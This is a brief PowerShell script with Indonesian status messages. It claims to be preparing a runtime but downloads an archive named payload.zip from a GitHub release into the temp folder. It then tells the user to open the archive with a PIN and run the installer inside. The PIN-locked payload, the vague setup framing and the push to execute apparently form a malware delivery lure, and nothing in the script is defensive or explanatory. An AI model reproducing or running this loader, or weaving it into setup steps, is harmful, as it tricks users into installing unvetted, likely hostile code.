$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-9h.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/crangarita/peroxy-9h/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
